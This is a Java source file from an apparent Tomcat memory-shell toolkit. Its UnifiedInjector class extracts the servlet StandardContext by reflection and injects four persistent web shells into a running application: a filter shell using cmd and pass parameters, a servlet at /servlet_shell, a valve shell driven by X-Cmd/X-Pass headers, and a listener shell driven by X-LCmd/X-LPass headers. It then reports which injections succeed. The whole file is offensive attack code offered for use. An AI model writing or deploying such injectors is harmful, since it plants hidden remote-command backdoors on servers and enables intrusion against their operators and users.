package org.sample.injector;

import org.sample.filter.FilterShellInjector;
import org.sample.listener.ListenerShellInjector;
import org.sample.servlet.ServletShellInjector;
import org.sample.utils.Reflections;
import org.sample.valve.ValveShellInjector;

import javax.servlet.ServletRequest;
import java.util.ArrayList;
import java.util.List;

public class UnifiedInjector {

    public static class InjectionResult {
        public final String type;
        public final boolean success;
        public final String message;

        public InjectionResult(String type, boolean success, String message) {
            this.type = type;
            this.success = success;
            this.message = message;
        }

        @Override
        public String toString() {
            return String.format("[%s] %s -- %s",
                    success ? "OK" : "FAIL", type, message);
        }
    }

    public static List<InjectionResult> injectAll(ServletRequest req) {
        ArrayList<InjectionResult> results = new ArrayList<>();

        Object ctx;
        try {
            ctx = Reflections.getStandardContext(req);
        } catch (Exception e) {
            results.add(new InjectionResult("ALL", false,
                    "Cannot extract StandardContext: " + e.getMessage()));
            return results;
        }

        return injectAll(ctx);
    }

    public static List<InjectionResult> injectAll(Object standardContext) {
        ArrayList<InjectionResult> results = new ArrayList<>();

        try {
            FilterShellInjector fsi = new FilterShellInjector(standardContext);
            boolean ok = fsi.inject();
            results.add(new InjectionResult("Filter",
                    ok, ok ? "cmd + pass params" : "dup"));
        } catch (Exception e) {
            results.add(new InjectionResult("Filter",
                    false, e.getClass().getSimpleName() + ": " + e.getMessage()));
        }

        try {
            ServletShellInjector ssi = new ServletShellInjector(standardContext);
            boolean ok = ssi.inject();
            results.add(new InjectionResult("Servlet",
                    ok, ok ? "/servlet_shell" : "dup"));
        } catch (Exception e) {
            results.add(new InjectionResult("Servlet",
                    false, e.getClass().getSimpleName() + ": " + e.getMessage()));
        }

        try {
            ValveShellInjector vsi = new ValveShellInjector(standardContext);
            boolean ok = vsi.inject();
            results.add(new InjectionResult("Valve",
                    ok, ok ? "X-Cmd + X-Pass headers" : "dup"));
        } catch (Exception e) {
            results.add(new InjectionResult("Valve",
                    false, e.getClass().getSimpleName() + ": " + e.getMessage()));
        }

        try {
            ListenerShellInjector lsi = new ListenerShellInjector(standardContext);
            boolean ok = lsi.inject();
            results.add(new InjectionResult("Listener",
                    ok, ok ? "X-LCmd + X-LPass headers" : "dup"));
        } catch (Exception e) {
            results.add(new InjectionResult("Listener",
                    false, e.getClass().getSimpleName() + ": " + e.getMessage()));
        }

        return results;
    }

    public static List<InjectionResult> injectAllFromThread() {
        ArrayList<InjectionResult> results = new ArrayList<>();

        Object ctx;
        try {
            ctx = Reflections.getStandardContextFromThread();
        } catch (Exception e) {
            results.add(new InjectionResult("ALL", false,
                    "Cannot extract StandardContext from thread: " + e.getMessage()));
            return results;
        }

        return injectAll(ctx);
    }

    public static void printResults(List<InjectionResult> results) {
        System.out.println();
        for (InjectionResult r : results) {
            System.out.println("  " + r);
        }

        long successCount = results.stream().filter(r -> r.success).count();
        System.out.println("  Total: " + successCount + "/" + results.size());
    }
}
